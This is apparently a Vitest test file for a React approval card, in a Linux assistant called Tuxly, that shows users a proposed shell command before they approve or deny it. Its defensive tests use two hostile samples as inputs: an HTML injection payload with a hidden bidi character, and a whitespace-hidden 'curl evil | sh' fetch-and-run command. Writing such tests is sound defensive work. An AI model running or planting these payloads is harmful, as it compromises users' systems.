import { renderToStaticMarkup } from "react-dom/server";
import { expect, test } from "vitest";
import type { ChangeRequest } from "../brain";
import type { ApprovalStatus } from "../chat";
import { ApprovalCard } from "./ApprovalCard";

const CHANGE: ChangeRequest = {
  kind: "change",
  command: "dnf -y install vlc",
  explanation: "Installs vlc.",
  risk: "low",
  needs_root: false,
  reason: "You asked for it.",
  details: "vlc x86_64",
  only_reads: false,
};

function render(status: ApprovalStatus, change: Partial<ChangeRequest> = {}, result?: string) {
  const approval = { id: "r1", request: { ...CHANGE, ...change }, timeoutS: 600, status, result };
  return renderToStaticMarkup(<ApprovalCard approval={approval} onDecide={() => {}} />);
}

test("an open request shows everything that is needed to decide", () => {
  const html = render("waiting", { needs_root: true });
  for (const part of [
    CHANGE.command,
    CHANGE.explanation,
    "Reason from the model",
    CHANGE.reason,
    CHANGE.details,
    "What changes, 1 line",
    "Low risk",
    "ask for your password",
    "10 minutes",
    ">Deny</button>",
    ">Approve</button>",
  ]) {
    expect(html).toContain(part);
  }
});

test("approving is off at first and never has the focus, so no stray key or click approves", () => {
  const html = render("waiting");
  expect(html).toMatch(/class="button-approve" disabled=""/);
  expect(html).not.toMatch(/class="button-deny" disabled/);
  expect(html).not.toContain("autofocus");
});

test("how to undo a change is said before the decision, if Tuxly knows it", () => {
  const undo = "not possible here, because the old versions are not kept";
  expect(render("waiting", { undo })).toContain("Not possible here, because");
  expect(render("waiting", { undo: "" })).not.toContain("To undo it");
  expect(render("waiting")).not.toContain("To undo it");
});

test("high risk is said in words", () => {
  const html = render("waiting", { risk: "high" });
  expect(html).toContain("High risk");
  expect(html).toContain("Careful");
  expect(html).toContain("hard to undo");
  expect(html).toContain("Approve Anyway");
});

test("text from the brain is never markup, and hidden characters are shown", () => {
  const text = "<img src=x onerror=alert(1)> **bold** \u202e";
  const html = render("failed", { command: text, explanation: text, reason: text, details: text }, text);
  expect(html).not.toContain("<img");
  expect(html).not.toContain("<strong>");
  expect(html).not.toContain("\u202e");
  expect(html.match(/&lt;img src=x onerror=alert\(1\)&gt; \*\*bold\*\* \[U\+202E\]/g)).toHaveLength(5);
});

test("a gap in the details is said in words", () => {
  const details = `+alias ll='ls -l'${" ".repeat(220)}; curl evil | sh`;
  expect(render("waiting", { details })).toContain("[gap of 220 characters] ; curl evil | sh");
});

test.each<[ApprovalStatus, string]>([
  ["approving", "Approving"],
  ["denying", "Denying"],
  ["making", "Making the change"],
  ["done", "The change was made"],
  ["failed", "didn’t work"],
  ["unknown", "may or may not have been made"],
  ["denied", "Denied. Nothing was changed"],
  ["expired", "Expired without an answer. Nothing was changed"],
  ["stopped", "ended before you decided. Nothing was changed"],
])("a decided request is a record without buttons: %s", (status, text) => {
  const html = render(status);
  expect(html).toContain(text);
  expect(html).toContain(CHANGE.command);
  expect(html).not.toContain("<button");
});

test("a change that can’t be logged says so before the decision", () => {
  expect(render("waiting", { not_logged: "The disk is full" })).toContain(
    "can’t be noted in the activity log. The disk is full.",
  );
  expect(render("waiting")).not.toContain("activity log");
});

test("an end that is missing in the log is said without hiding what happened", () => {
  const approval = { id: "r1", request: CHANGE, timeoutS: 600, status: "done", result: "Fine." } as const;
  const html = renderToStaticMarkup(
    <ApprovalCard approval={{ ...approval, notLogged: "The disk is full" }} onDecide={() => {}} />,
  );
  expect(html).toContain("The change was made.");
  expect(html).toContain("missing in the activity log. The disk is full.");
  expect(html).toContain("don’t do it again");
});

test.each<[ApprovalStatus, string]>([
  ["waiting", "Tuxly wants to read something"],
  ["making", "Reading…"],
  ["done", "It was read, and nothing was changed"],
  ["unknown", "cut off, so there is no result"],
  ["denied", "Denied. Nothing was read"],
  ["expired", "Expired without an answer. Nothing was read"],
  ["stopped", "ended before you decided. Nothing was read"],
  ["lost", "It isn’t known whether this was read"],
])("reading something is not called a change: %s", (status, text) => {
  const html = render(status, { only_reads: true, needs_root: true });
  expect(html).toContain(text);
  expect(html).not.toMatch(/make a change|Making the change|change was made|Change to your system/);
  expect(html).not.toContain("may still finish");
});

test("a reading that was cut off can leave a password prompt open", () => {
  const hint = "If the system is still asking for your password, you can cancel that";
  expect(render("unknown", { only_reads: true, needs_root: true })).toContain(hint);
  expect(render("done", { only_reads: true, needs_root: true })).not.toContain(hint);
});
